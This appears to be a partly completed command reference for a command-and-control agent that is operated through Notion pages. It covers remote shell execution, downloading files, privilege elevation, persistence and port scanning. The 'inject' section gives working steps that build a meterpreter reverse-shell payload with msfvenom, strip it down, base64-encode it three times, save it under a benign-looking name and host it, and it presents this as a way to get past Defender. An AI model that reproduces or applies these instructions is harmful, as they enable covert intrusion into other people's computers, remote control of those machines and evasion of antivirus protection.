Once an agent has checked in to your listener page and you have a session on the target, how do you interact with it?

## Basic Command Usage
All agent commands are interpreted and executed by using this syntax on the agent session page:

[pic of command]

That means that from the agent's page, make a To-Do block (use the keyboard shortcut `/todo` and select from the list), then enter your command, then add the 🎯 emoji at the end. The agent identifies a to-do block with a target emoji in it as a command to execute on the host.

Once a command is executed, the to-do block is checked and the output is added to the page in a code block:

[pic of command executed]

If you want to rerun the same command, uncheck the box and it will run at the next check-in!

[pic of unchecked command -> running again]

**Note:** the agent only interprets a to-do block as a command if it is in the outer-most section of the page. So if your command is not running, try hitting escape until the to-do block is sitting furthest to the left on the page. If you put a to-do block as a child of another block on the page, the agent will not interpret it:

[pic of example of child block vs left-most block]

# Commands
These are all of the available commands for the agent, what they do, their usage, and some examples.

## `cd`
**Usage:** `cd [dir]`

**Description:** Changes directory without invoking the shell. Relative paths are accepted.

**Options:**

**Examples:**

## `download`
**Usage:** `download [url] [[path]]` 

**Description:** Downloads file from a url. If `[path]` is provided, that is where the file will be written, if it can be. If `[path]` is not provided, the final component of the URI will be used as the filename.

**Options:**

**Examples:**

## `elevate`
**Usage:** `elevate [method] [[params]]`

**Description:** Attempt to elevate permissions using the designated `method`. Available methods depend on platform.

**Options:**

**Examples:**

## `getprivs`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `inject` (Windows Only)
**Usage:** `inject [url] [pid] [b64_iterations]`

**Description:** Injects shellcode into the given PID using process injection (`CreateRemoteThread`). The shellcode is downloaded from `[url]` and injected into the given `[pid]`. The command expects a file of comma-separated hex values, encoded in base64 `[b64_iterations]` number of times. This technique allows the shellcode to bypass Defender detections quite effectively.

An example process for creating the file might be:

```bash
# Create the payload
msfvenom -p x64/windows/meterpreter_reverse_tcp -f csharp -o payload.cs LHOST=<your listener> LPORT=<listening port>
```
Then remove any characters that are not `0xNN` or `,`. Save this as a new file, like `note.txt` or something else benign-looking.

```bash
# Remove unwanted characters
sed -i "s/[^0x0-9]//g" payload.cs > note.txt
```
Then encode the data `[b64_iterations]` number of times.

```bash
# Encode the data (-w 0 keeps newlines out). Here we'll do 3 times
base64 -w 0 note.txt | base64 -w 0 | base64 -w 0 > note_encoded.txt
```
The payload can then be hosted anywhere you like, including on a Notion page!

**Options:**

**Examples:**

## `persist`
**Usage:** `persist [method] [[params]]`

**Description:** Gain persistence via a number of different `method`s. Available techniques vary depending on platform.

**Options:**

Examples:

## `portscan`
**Usage:** `portscan [IP/CIDR] [allport (true/false)] [concurrency] [timeout]`

**Description:** Initiates a rapid TCP portscan for a single target IP, or a CIDR-notated subnet.

**Options:**

**Examples:**

* Scan common ports on a `/24` subnet: `portscan 192.168.1.0/24 false 10 0`
* Scan all ports on a single target, slowing down the scanner: `portscan 192.168.1.12 true 10 5`

## `ps`
**Usage:** `ps`

**Description:** Lists processes. Returns the PID and process name of each discovered process. This command does not use the shell.

**Options:**

**Examples:**

## `pwd`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `runas`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `save`
**Usage:**

**Description:**

**Options:**

**Examples:**

## `shell`
**Usage:** `shell [command] `

**Description:** Executes the given shell command. Output or error will be returned. On Linux, executes the command by calling `/bin/bash`. On Windows, executes the command by calling `cmd.exe`

**Options:**

**Examples:**

## `shutdown`
**Usage:** `shutdown`

**Description:** Shuts down the agent. Stops the agent process on the host. No further commands can be issued to the agent.

**Options:**

**Examples:**

## `sleep`
**Usage:**

**Description:**

**Options:**

**Examples:**
